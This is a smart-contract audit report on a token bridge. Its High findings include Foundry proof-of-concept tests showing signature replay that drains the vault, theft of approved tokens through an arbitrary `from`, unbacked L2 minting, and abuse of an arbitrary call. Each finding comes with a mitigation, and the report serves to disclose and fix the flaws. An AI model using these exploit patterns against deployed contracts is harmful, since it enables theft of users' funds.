# High

### [H-1] `L1BossBridge::withdrawTokensToL1` is vulnerable to signature replay attacks

IMPACT: HIGH
LIKELIHOOD: HIGH

**Description:** 
The `withdrawTokensToL1` function (and the underlying `sendToL1` function) does not implement any mechanism to prevent the reuse of a valid signature. It lacks nonces, timestamps, or a mapping of already used signature hashes. This allows anyone to capture a valid signed message and replay it multiple times to the bridge.

**Impact:** 
An attacker can capture a single valid withdrawal signature and replay it until the `L1Vault` is completely drained of all its tokens.

**Proof of Concept:**
The following test demonstrates how a single signature for a 100 token withdrawal can be replayed to drain a vault containing 1100 tokens.

```javascript
    function testSignatureReplay() public {
        address attacker = makeAddr("attacker");
        // Assume the vault already holds some tokens
        uint256 vaultInitialBalance = 1000e18;
        uint attackerInitialBalance = 100e18;
        deal(address(token), address(vault), vaultInitialBalance);
        deal(address(token), address(attacker), attackerInitialBalance);

        // The attacker deposits tokens to the vault
        vm.startPrank(attacker);
        token.approve(address(tokenBridge), type(uint256).max);
        tokenBridge.depositTokensToL2(attacker, attacker, attackerInitialBalance);

        // Send the tokens back to L1
        // The operator is going to sign the withdrawal request
        bytes memory message = abi.encode(address(token), 0, abi.encodeCall(IERC20.transferFrom, (address(vault), attacker, attackerInitialBalance)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(operator.key, MessageHashUtils.toEthSignedMessageHash(keccak256(message)));
        
        // Replay the signature until the vault is empty
        while(token.balanceOf(address(vault)) > 0) {
            tokenBridge.withdrawTokensToL1(attacker, attackerInitialBalance, v, r, s);    
        } 
        
        assertEq(token.balanceOf(address(attacker)), vaultInitialBalance + attackerInitialBalance);
        assertEq(token.balanceOf(address(vault)), 0);
    }
```

**Recommended Mitigation:** 
Implement a nonce system or a mapping to track used message hashes.

```diff
+   mapping(bytes32 => bool) public s_usedMessages;

    function sendToL1(uint8 v, bytes32 r, bytes32 s, bytes memory message) public nonReentrant whenNotPaused {
+       bytes32 messageHash = keccak256(message);
+       if (s_usedMessages[messageHash]) {
+           revert L1BossBridge__MessageAlreadyUsed();
+       }
+       s_usedMessages[messageHash] = true;

        address signer = ECDSA.recover(MessageHashUtils.toEthSignedMessageHash(messageHash), v, r, s);
        // ... rest of the function
    }
```


### [H-2] Arbitrary `from` in `L1BossBridge::depositTokensToL2` allows stealing approved tokens from other users

IMPACT: HIGH
LIKELIHOOD: HIGH

**Description:** 
The `depositTokensToL2` function takes a `from` parameter that is used directly in `token.safeTransferFrom(from, address(vault), amount)`. Since the function does not validate that `from == msg.sender`, any user can specify an arbitrary `from` address.

**Impact:** 
If a user has approved the `L1BossBridge` contract to spend their tokens (a required step for using the bridge), an attacker can call `depositTokensToL2` using the victim's address as the `from` parameter and their own address as the `l2Recipient`, effectively stealing the victim's tokens and moving them to the attacker's account on L2.

**Proof of Concept:**

```javascript
    function testCanMoveApprovedTokensFromOtherUsers() public {
        // User approve tokens to bridge
        vm.prank(user);
        token.approve(address(tokenBridge), type(uint256).max);

        // Attacker bridge tokens on behalf of user to his address
        uint256 depositAmount = token.balanceOf(user);
        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);
        
        tokenBridge.depositTokensToL2(user, attacker, depositAmount);

        assertEq(token.balanceOf(user), 0);
        assertEq(token.balanceOf(address(vault)), depositAmount);
    }
```

**Recommended Mitigation:** 
Remove the `from` parameter and use `msg.sender` as the source of tokens.

```diff
-   function depositTokensToL2(address from, address l2Recipient, uint256 amount) external whenNotPaused {
+   function depositTokensToL2(address l2Recipient, uint256 amount) external whenNotPaused {
        if (token.balanceOf(address(vault)) + amount > DEPOSIT_LIMIT) {
            revert L1BossBridge__DepositLimitReached();
        }
-       token.safeTransferFrom(from, address(vault), amount);
+       token.safeTransferFrom(msg.sender, address(vault), amount);
-       emit Deposit(from, l2Recipient, amount);
+       emit Deposit(msg.sender, l2Recipient, amount);
    }
```


### [H-3] `L1BossBridge::depositTokensToL2` allows infinite L2 minting by transferring from the Vault itself

IMPACT: HIGH
LIKELIHOOD: HIGH

**Description:** 
Because the bridge allows any arbitrary `from` address and the `L1Vault` gives infinite approval to the `L1BossBridge` contract upon deployment, an attacker can specify the `L1Vault`'s address as the `from` parameter. 

**Impact:** 
This allows an attacker to repeatedly call `depositTokensToL2` using the Vault as the source. Since the tokens are moved from the Vault back to the Vault, the balance remains the same, but the bridge emits a `Deposit` event each time. The off-chain relayer will see these events and mint tokens on L2 to the attacker's address. This leads to infinite inflation of the wrapped token on L2, backed by nothing.

**Proof of Concept:**

```javascript
    function testCanTransferTokensFromVaultToVault() public {
        deal(address(token), address(vault), 500 ether);
        uint256 vaultBalanceBefore = token.balanceOf(address(vault));

        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);

        // Attacker triggers multiple deposit events for the tokens already in the vault
        for (uint256 i = 0; i < 10; i++) {            
            tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalanceBefore);
        }

        assertEq(token.balanceOf(address(vault)), vaultBalanceBefore);
        // Attacker has now triggered events to mint 5000 ether on L2 while only 500 are locked.
    }
```

**Recommended Mitigation:** 
The mitigation for H-2 (using `msg.sender`) also fixes this issue.


### [H-4] Arbitrary Call Execution & Gas Griefing in `L1BossBridge::sendToL1`

IMPACT: HIGH
LIKELIHOOD: LOW/MEDIUM (Ranked HIGH due to cumulative impact)

**Description:** 
The `sendToL1` function executes an arbitrary low-level call based on the decoded `message` parameter: `target.call{ value: value }(data)`. While this requires a signature from an authorized operator, it places absolute trust in the signer and provides a massive attack surface if a signer is compromised or acts maliciously. Additionally, it allows calling any contract, including the bridge itself or its vault.

**Impact:** 
1. **Theft of tokens:** An attacker with a compromised signature can execute `IERC20.transferFrom` on any user who has approved the bridge.
2. **Escalation of Privilege:** The bridge can call `L1Vault::approveTo` to grant an attacker full control over the vault's funds.
3. **Gas Griefing / DoS:** An attacker can point the `target` to a contract designed to consume an infinite loop of gas, draining the funds of whoever calls the function (the relayer or user) or causing a DoS if the gas consumed hits block limits.

**Proof of Concept:**
The following tests demonstrate stealing funds from a user and taking control of the vault.

```javascript
    function testCanStealFromUserViaSendToL1() public {
        // ... (Victim approves bridge)
        bytes memory maliciousMessage = abi.encode(
            address(token),
            0,
            abi.encodeCall(IERC20.transferFrom, (victim, attacker, amount))
        );
        // ... (Sign message)
        tokenBridge.sendToL1(v, r, s, maliciousMessage);
        assertEq(token.balanceOf(attacker), amount);
    }

    function testCanDrainVaultViaApproveTo() public {
        // ... (Attacker gets signature for vault.approveTo)
        bytes memory maliciousMessage = abi.encode(
            address(vault),
            0,
            abi.encodeCall(L1Vault.approveTo, (attacker, type(uint256).max))
        );
        // ... (Sign message)
        tokenBridge.sendToL1(v, r, s, maliciousMessage);
        // Attacker now has unlimited allowance from the vault!
    }
```

**Recommended Mitigation:** 
Remove arbitrary low-level calls. Instead, implement specific functions for each intended action (e.g., `withdrawTokens`) and use a whitelist for allowed tokens and targets. If gas griefing is a concern, use `.call{gas: MAX_GAS}` for any external call.


### [H-5] `TokenFactory::deployToken` is incompatible with ZKSync and other L2s with custom deployment logic

IMPACT: HIGH
LIKELIHOOD: HIGH

**Description:** 
The `deployToken` function uses the `create` opcode (via assembly) to deploy new contracts. ZKSync Era, for example, does not support the same `create` opcode behavior as Ethereum and requires contract types to be known at compile time or the use of specific system contracts. The documentation states that ZKSync requires `CREATE2` and separate bytecode handling.

**Impact:** 
The `TokenFactory` will fail to deploy tokens on ZKSync or similar L2 networks that deviate from standard EVM deployment behavior, rendering the bridge unusable on those chains.

**Recommended Mitigation:** 
Use standard Solidity `new` keyword for deployments where possible, or if custom bytecode is required, ensure compatibility with the target chain's deployment mechanism (e.g., following ZKSync's guide for factory contracts).


# Low

### [L-1] Unsafe ERC20 operations in `withdrawTokensToL1`

IMPACT: LOW
LIKELIHOOD: LOW

**Description:** 
The `withdrawTokensToL1` function encodes a `transferFrom` call to the token contract. However, many ERC20 tokens do not revert on failure and instead return `false`. The generic `sendToL1` call checks for the success of the *call*, but if the token contract itself returns `false` inside a successful transaction, the bridge will proceed as if the transfer succeeded.

**Recommended Mitigation:** 
Use OpenZeppelin's `SafeERC20` library or manually check the return value of the operation. Since `withdrawTokensToL1` uses an encoded call, ensure the decoding of the return value is handled and validated.


### [L-2] Missing return value check for `token.approve` in `L1Vault.sol`

IMPACT: LOW
LIKELIHOOD: LOW

**Description:** 
In `L1Vault::approveTo`, the contract calls `token.approve(target, amount)` without checking the return value.

```javascript
    function approveTo(address target, uint256 amount) external onlyOwner {
        token.approve(target, amount);
    }
```

**Impact:** 
If the token's `approve` function fails and returns `false` (standard in some ERC20 implementations), the vault will believe the approval was successful when it wasn't.

**Recommended Mitigation:** 
Wrap the call in a `require` or use `SafeERC20`.

```diff
-   token.approve(target, amount);
+   bool success = token.approve(target, amount);
+   if (!success) {
+       revert L1Vault__ApproveFailed();
+   }
```


# Informational

### [I-1] Solidity version 0.8.20 has known severe issues

The project uses `pragma solidity 0.8.20`. This version is known to have specific issues related to the `PUSH0` opcode and other compiler-level bugs. It is recommended to use a more stable version like `0.8.19` or `0.8.21+` depending on the target chain.

### [I-2] `PUSH0` opcode is not supported by all chains

Solidity 0.8.20 introduces the `PUSH0` opcode. Many L2s and sidechains (e.g., Arbitrum, Polygon) did not support this opcode at the time of 0.8.20's release. Deploying this bytecode to an incompatible chain will result in deployment failure or runtime reverts.

### [I-3] Missing indexed fields in events

Several events in `L1BossBridge.sol` and `TokenFactory.sol` lack the `indexed` keyword for address parameters, which makes it difficult for off-chain services to filter and track specific users or tokens.

### [I-4] Large literal values should use scientific notation or underscores

Large numbers like `1000000000000000000` or `100000 ether` are hard to read. Use `1e18` or `100_000 ether` for better readability.

### [I-5] Use `immutable` and `constant` to save gas and improve security

- `L1Vault::token` should be `immutable` as it is set in the constructor.
- `L1BossBridge::DEPOSIT_LIMIT` should be `constant`.

### [I-6] Event emission order

Ensure events are emitted before any external calls (even if using `nonReentrant`) to follow best practices and avoid potential issues with front-running or state synchronization in off-chain indexers.

### [I-7] Discrepancy between NatSpec and code in `sendToL1`

The NatSpec for the `message` parameter states it "can be blank", but the code uses `abi.decode`, which will revert if the message is empty.


### [I-8] Missing Fuzz Testing

The project lacks fuzz testing (invariant testing), which is crucial for identifying edge cases and unexpected behaviors in the bridge logic, especially for critical functions like `depositTokensToL2` and `withdrawTokensToL1`. It is highly recommended to implement fuzz tests to ensure the robustness of the system against a wide range of inputs.

# Gas

### [G-1] Function visibility should be `external` instead of `public`

Functions like `TokenFactory::deployToken` and `L1BossBridge::sendToL1` are not called internally. Changing their visibility from `public` to `external` reduces gas costs by avoiding copying arguments to memory.

### [G-2] Inefficient contract deployment in `TokenFactory`

Using low-level assembly for `create` is often more gas-intensive and error-prone than using the standard `new` keyword with pre-compiled bytecode in modern Solidity versions.
